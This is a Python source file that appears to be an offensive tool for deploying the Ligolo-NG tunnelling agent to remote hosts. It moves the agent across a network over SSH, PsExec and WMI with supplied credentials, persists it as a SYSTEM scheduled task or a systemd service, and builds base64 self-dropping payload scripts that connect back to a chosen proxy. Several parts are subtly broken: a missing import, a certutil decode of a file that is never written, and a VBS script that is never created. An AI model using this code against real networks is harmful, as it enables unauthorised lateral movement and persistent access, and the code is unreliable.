"""Agent deployment system"""

import os
import subprocess
import paramiko
import logging
from typing import Dict, Optional
import platform
import base64

logger = logging.getLogger(__name__)

class AgentDeployer:
    """Deploy ligolo agent to remote hosts"""
    
    def __init__(self, agent_binary_path: str = "/usr/local/bin/ligolo-agent"):
        self.agent_binary_path = agent_binary_path
        self.deployment_scripts = {}
        self._load_deployment_scripts()
    
    def _load_deployment_scripts(self):
        """Load platform-specific deployment scripts"""
        
        # Linux deployment script
        self.deployment_scripts['linux'] = '''#!/bin/bash
PROXY_ADDR="{proxy_addr}"
AGENT_PATH="/tmp/ligolo-agent"
IGNORE_CERT="{ignore_cert}"

# Download or copy agent
{agent_transfer}

# Make executable
chmod +x $AGENT_PATH

# Create systemd service
cat > /tmp/ligolo-agent.service << EOL
[Unit]
Description=Ligolo-NG Agent
After=network.target

[Service]
Type=simple
ExecStart=$AGENT_PATH -connect $PROXY_ADDR {cert_flag}
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
EOL

# Install and start service
sudo mv /tmp/ligolo-agent.service /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable ligolo-agent
sudo systemctl start ligolo-agent
'''
        
        # Windows deployment script
        self.deployment_scripts['windows'] = '''@echo off
set PROXY_ADDR={proxy_addr}
set AGENT_PATH=C:\\Windows\\Temp\\ligolo-agent.exe

REM Download or copy agent
{agent_transfer}

REM Create scheduled task for persistence
schtasks /create /tn "LigoloAgent" /tr "%AGENT_PATH% -connect %PROXY_ADDR% {cert_flag}" /sc onstart /ru SYSTEM /rl HIGHEST /f

REM Start agent
start /b %AGENT_PATH% -connect %PROXY_ADDR% {cert_flag}
'''
    
    def deploy_ssh(self, host: str, port: int, username: str, 
                   password: Optional[str] = None, key_file: Optional[str] = None,
                   proxy_addr: str = "", platform_type: str = "linux",
                   ignore_cert: bool = False, auto_start: bool = True) -> bool:
        """Deploy agent via SSH"""
        try:
            # Create SSH client
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            # Connect
            connect_kwargs = {
                'hostname': host,
                'port': port,
                'username': username
            }
            
            if key_file:
                connect_kwargs['key_filename'] = key_file
            else:
                connect_kwargs['password'] = password
            
            ssh.connect(**connect_kwargs)
            logger.info(f"Connected to {host}:{port}")
            
            # Transfer agent binary
            sftp = ssh.open_sftp()
            remote_path = "/tmp/ligolo-agent" if platform_type == "linux" else "C:\\Windows\\Temp\\ligolo-agent.exe"
            sftp.put(self.agent_binary_path, remote_path)
            sftp.chmod(remote_path, 0o755)
            logger.info(f"Agent transferred to {remote_path}")
            
            # Prepare deployment script
            script = self.deployment_scripts[platform_type].format(
                proxy_addr=proxy_addr,
                ignore_cert="-ignore-cert" if ignore_cert else "",
                cert_flag="-ignore-cert" if ignore_cert else "",
                agent_transfer=f"# Agent already transferred to {remote_path}"
            )
            
            # Execute deployment script
            if platform_type == "linux":
                stdin, stdout, stderr = ssh.exec_command(f"bash -c '{script}'")
            else:
                # For Windows, create and execute batch file
                batch_path = "C:\\Windows\\Temp\\deploy_ligolo.bat"
                sftp_file = sftp.file(batch_path, 'w')
                sftp_file.write(script)
                sftp_file.close()
                stdin, stdout, stderr = ssh.exec_command(f"cmd /c {batch_path}")
            
            # Check result
            exit_code = stdout.channel.recv_exit_status()
            
            if exit_code == 0:
                logger.info(f"Agent deployed successfully to {host}")
                return True
            else:
                error = stderr.read().decode()
                logger.error(f"Deployment failed: {error}")
                return False
                
        except Exception as e:
            logger.error(f"SSH deployment failed: {e}")
            return False
        finally:
            try:
                ssh.close()
            except:
                pass
    
    def generate_payload(self, proxy_addr: str, platform_type: str = "linux",
                        ignore_cert: bool = False) -> str:
        """Generate deployment payload/script"""
        
        # Read agent binary
        with open(self.agent_binary_path, 'rb') as f:
            agent_data = f.read()
        
        # Encode agent
        agent_b64 = base64.b64encode(agent_data).decode()
        
        if platform_type == "linux":
            payload = f'''#!/bin/bash
# Ligolo-NG Agent Deployment Payload
AGENT_B64="{agent_b64}"
echo $AGENT_B64 | base64 -d > /tmp/ligolo-agent
chmod +x /tmp/ligolo-agent
nohup /tmp/ligolo-agent -connect {proxy_addr} {"-ignore-cert" if ignore_cert else ""} &
'''
        elif platform_type == "windows":
            payload = f'''@echo off
REM Ligolo-NG Agent Deployment Payload
set AGENT_B64={agent_b64}
certutil -decode -f agent.tmp C:\\Windows\\Temp\\ligolo-agent.exe
del agent.tmp
start /b C:\\Windows\\Temp\\ligolo-agent.exe -connect {proxy_addr} {"-ignore-cert" if ignore_cert else ""}
'''
        else:
            payload = f"# Unsupported platform: {platform_type}"
        
        return payload
    
    def deploy_psexec(self, host: str, username: str, password: str,
                      proxy_addr: str, ignore_cert: bool = False) -> bool:
        """Deploy via PSExec for Windows"""
        try:
            # Check if psexec is available
            psexec_path = self._find_psexec()
            if not psexec_path:
                logger.error("PSExec not found")
                return False
            
            # Copy agent to target
            copy_cmd = [
                psexec_path,
                f"\\\\{host}",
                "-u", username,
                "-p", password,
                "-c",
                self.agent_binary_path
            ]
            
            result = subprocess.run(copy_cmd, capture_output=True, text=True)
            
            if result.returncode != 0:
                logger.error(f"Failed to copy agent: {result.stderr}")
                return False
            
            # Execute agent
            exec_cmd = [
                psexec_path,
                f"\\\\{host}",
                "-u", username,
                "-p", password,
                "-d",  # Don't wait
                "-s",  # Run as SYSTEM
                "C:\\Windows\\ligolo-agent.exe",
                "-connect", proxy_addr
            ]
            
            if ignore_cert:
                exec_cmd.append("-ignore-cert")
            
            result = subprocess.run(exec_cmd, capture_output=True, text=True)
            
            if result.returncode == 0:
                logger.info(f"Agent deployed to {host} via PSExec")
                return True
            else:
                logger.error(f"Failed to execute agent: {result.stderr}")
                return False
                
        except Exception as e:
            logger.error(f"PSExec deployment failed: {e}")
            return False
    
    def _find_psexec(self) -> Optional[str]:
        """Find PSExec binary"""
        possible_paths = [
            "/usr/bin/psexec",
            "/usr/local/bin/psexec",
            "/opt/psexec/psexec",
            "psexec"  # In PATH
        ]
        
        for path in possible_paths:
            if os.path.exists(path) or shutil.which(path):
                return path
        
        return None
    
    def deploy_wmi(self, host: str, username: str, password: str,
                   proxy_addr: str, ignore_cert: bool = False) -> bool:
        """Deploy via WMI for Windows"""
        try:
            import wmi
            
            # Connect to remote host
            conn = wmi.WMI(host, user=username, password=password)
            
            # Copy agent binary (base64 encoded)
            with open(self.agent_binary_path, 'rb') as f:
                agent_data = base64.b64encode(f.read()).decode()
            
            # Create VBS script to decode and execute
            vbs_script = f'''
Set objFSO = CreateObject("Scripting.FileSystemObject")
Set objFile = objFSO.CreateTextFile("C:\\Windows\\Temp\\agent.b64", True)
objFile.WriteLine "{agent_data}"
objFile.Close

Set objShell = CreateObject("WScript.Shell")
objShell.Run "certutil -decode C:\\Windows\\Temp\\agent.b64 C:\\Windows\\Temp\\ligolo-agent.exe", 0, True
objShell.Run "C:\\Windows\\Temp\\ligolo-agent.exe -connect {proxy_addr} {"-ignore-cert" if ignore_cert else ""}", 0, False
'''
            
            # Execute VBS script
            process_id, return_value = conn.Win32_Process.Create(
                CommandLine=f'cscript //B //NoLogo C:\\Windows\\Temp\\deploy.vbs'
            )
            
            if return_value == 0:
                logger.info(f"Agent deployed to {host} via WMI")
                return True
            else:
                logger.error(f"WMI deployment failed with code {return_value}")
                return False
                
        except Exception as e:
            logger.error(f"WMI deployment failed: {e}")
            return False
